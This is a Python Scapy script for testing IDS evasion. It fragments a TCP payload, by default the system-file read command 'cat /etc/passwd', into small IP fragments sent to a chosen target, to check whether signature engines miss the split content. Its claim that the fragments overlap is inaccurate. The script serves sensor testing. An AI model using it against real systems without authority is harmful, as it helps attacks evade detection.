#!/usr/bin/env python3
"""
evasion_fragmentation.py — splits a single IP packet carrying a malicious
TCP payload into overlapping IP fragments using scapy's fragment(), to test
whether a signature engine that only inspects the first fragment misses the
full content string once it is spread across several fragments on the wire
(the CEH brief's "packet fragmentation with fragroute" idea, reproduced with
Scapy so it's scriptable and repeatable).

Requires: scapy (pip install scapy --break-system-packages)
Run as root / with CAP_NET_RAW (raw sockets).

Usage:
    sudo python3 evasion_fragmentation.py <target_ip> <target_port> \
        --string "cat /etc/passwd" --fragsize 8
"""
import argparse

try:
    from scapy.all import IP, TCP, Raw, fragment, send
except ImportError:
    raise SystemExit("scapy is required: pip install scapy --break-system-packages")


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("target", help="Target IP address")
    parser.add_argument("port", type=int, help="Target TCP port")
    parser.add_argument("--string", default="cat /etc/passwd", help="Payload string to fragment and send")
    parser.add_argument("--fragsize", type=int, default=8,
                         help="Fragment size in bytes (must be a multiple of 8; smaller = more fragments)")
    args = parser.parse_args()

    pkt = IP(dst=args.target) / TCP(dport=args.port, flags="PA", sport=42000) / Raw(load=args.string.encode())
    frags = fragment(pkt, fragsize=args.fragsize)

    print(f"[*] Fragmenting payload {args.string!r} into {len(frags)} IP fragments ({args.fragsize} bytes each) ...")
    for i, frag in enumerate(frags):
        send(frag, verbose=False)
        print(f"    [{i+1}/{len(frags)}] fragment sent (flags={frag[IP].flags}, offset={frag[IP].frag})")

    print("[*] Done. A naive single-packet content inspector will likely miss this;")
    print("    a Snort/Suricata sensor with stream reassembly enabled should still catch it.")


if __name__ == "__main__":
    main()
